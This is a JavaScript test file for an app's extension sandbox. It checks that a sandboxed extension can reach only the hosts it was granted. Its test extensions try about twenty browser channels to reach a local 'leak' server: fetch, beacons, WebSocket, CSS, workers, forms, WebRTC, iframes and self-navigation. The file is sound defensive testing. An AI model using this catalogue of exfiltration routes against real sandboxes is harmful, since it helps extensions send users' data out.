// Idea 003 (ADR 0002) — leaks: a sandboxed extension reaches only the hosts it was granted. Every known way
// around that (fetch, beacons, XHR, EventSource, WebSocket, images, CSS, scripts, imports, workers, media, forms,
// popups, ping, WebRTC, nested frames, meta refresh, navigating itself away) must miss a local test server
// (story 67). The granted host does work.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { createSocket } from "node:dgram";
import { useApp } from "./lib.mjs";
import { vaultWith, decisionsFile, boxShowing } from "./extensions-lib.mjs";

const app = useApp();
const leak = { hits: [], port: 0, udpPort: 0 };
const granted = { hits: [], port: 0 };
let servers = [];

const listen = (record) => new Promise(resolve => {
  const server = createServer((req, res) => {
    record.hits.push(`${req.method} ${req.url}`);
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Content-Type", req.url.endsWith(".js") ? "text/javascript" : "text/plain");
    res.end(req.url.endsWith(".js") ? "export const remote = 'liberado';" : "ok");
  });
  server.on("upgrade", (req, socket) => { record.hits.push(`UPGRADE ${req.url}`); socket.destroy(); });
  server.listen(0, "127.0.0.1", () => { record.port = server.address().port; servers.push(server); resolve(); });
});

before(async () => {
  await listen(leak);
  await listen(granted);
  const udp = createSocket("udp4");
  udp.on("message", () => leak.hits.push("UDP"));
  await new Promise(r => udp.bind(0, "127.0.0.1", r));
  leak.udpPort = udp.address().port;
  servers.push(udp);
});
after(() => servers.forEach(s => s.close()));

const attempts = () => `export const meta = { name: "Vazadora" };
export const permissions = { network: ["http://127.0.0.1:${granted.port}"] };
export default async function (host) {
  const L = "http://127.0.0.1:${leak.port}";
  const done = [];
  const t = (name, fn) => { try { fn(); done.push(name); } catch (e) { done.push(name + ": " + e.name); } };
  const body = document.body;
  t("fetch", () => fetch(L + "/fetch").catch(() => {}));
  t("sendBeacon", () => navigator.sendBeacon(L + "/beacon", "x"));
  t("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", L + "/xhr"); x.send(); });
  t("EventSource", () => new EventSource(L + "/sse"));
  t("WebSocket", () => new WebSocket("ws://127.0.0.1:${leak.port}/ws"));
  t("img", () => { const i = new Image(); i.src = L + "/img"; body.append(i); });
  t("css", () => { const d = document.createElement("div"); d.style.backgroundImage = "url(" + L + "/css)"; body.append(d); });
  t("@import", () => { const s = document.createElement("style"); s.textContent = "@import url(" + L + "/import.css);"; document.head.append(s); });
  t("prefetch", () => { const l = document.createElement("link"); l.rel = "prefetch"; l.href = L + "/prefetch"; document.head.append(l); });
  t("script", () => { const s = document.createElement("script"); s.src = L + "/script.js"; document.head.append(s); });
  t("import()", () => import(L + "/module.js").catch(() => {}));
  t("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('" + L + "/worker')"]))));
  t("audio", () => { const a = new Audio(L + "/audio"); a.play().catch(() => {}); });
  t("form", () => { const f = document.createElement("form"); f.action = L + "/form"; f.method = "post"; body.append(f); f.submit(); });
  t("window.open", () => window.open(L + "/popup"));
  t("RTCPeerConnection", () => { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${leak.udpPort}" }] }); pc.createDataChannel("x"); pc.createOffer().then(o => pc.setLocalDescription(o)); });
  t("iframe", () => { const f = document.createElement("iframe"); f.src = L + "/iframe"; body.append(f); });
  t("iframe vazio → fetch", () => { const f = document.createElement("iframe"); body.append(f); f.contentWindow.fetch(L + "/nested-fetch").catch(() => {}); });
  t("iframe vazio → RTC", () => { const f = document.createElement("iframe"); body.append(f); new f.contentWindow.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${leak.udpPort}" }] }); });
  t("iframe vazio → navegar", () => { const f = document.createElement("iframe"); body.append(f); f.contentWindow.location.href = L + "/nested-nav"; });
  // the granted host works, for fetch and for module imports
  const ok = await fetch("http://127.0.0.1:${granted.port}/ok").then(r => r.text(), () => "bloqueado");
  const mod = await import("http://127.0.0.1:${granted.port}/lib.js").then(m => m.remote, () => "bloqueado");
  host.views.add("status", { id: "vazadora", mount(c) { c.textContent = "liberado: " + ok + "/" + mod; } });
}
`;

// navigating away replaces the box's own page (blocked: an error page), so these live in an extension of their own
const runaway = () => `export default function () {
  const L = "http://127.0.0.1:${leak.port}";
  // a link with ping: following it is a navigation too
  const a = document.createElement("a"); a.href = L + "/link"; a.ping = L + "/ping"; document.body.append(a); a.click();
  const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=" + L + "/refresh"; document.head.append(m);
  setTimeout(() => { location.href = L + "/self-navigation"; }, 100);
  setTimeout(() => { location.replace(L + "/self-replace"); }, 200);
}
`;

test("nenhum caminho conhecido alcança um host não concedido; o host concedido funciona", async () => {
  const vault = vaultWith({ "vazadora.js": attempts(), "fujona.js": runaway() },
    decisionsFile({ vazadora: "sandbox", fujona: "sandbox" }, { granted: { vazadora: { network: [`http://127.0.0.1:${granted.port}`] } } }));
  const { page, errors, close } = await app.open({ vault });
  try {
    leak.hits.length = 0; granted.hits.length = 0;
    await app.openWorkspace(page);
    assert.ok(await boxShowing(page, "liberado: ok/liberado"), "o host concedido respondeu");
    await page.waitForTimeout(3000);
    assert.deepEqual(leak.hits, [], "o servidor de vazamento foi alcançado");
    assert.ok(granted.hits.includes("GET /ok"));
    void errors; // errors thrown inside the box by blocked attempts are expected; the app page itself stays clean
  } finally { await close(); }
});
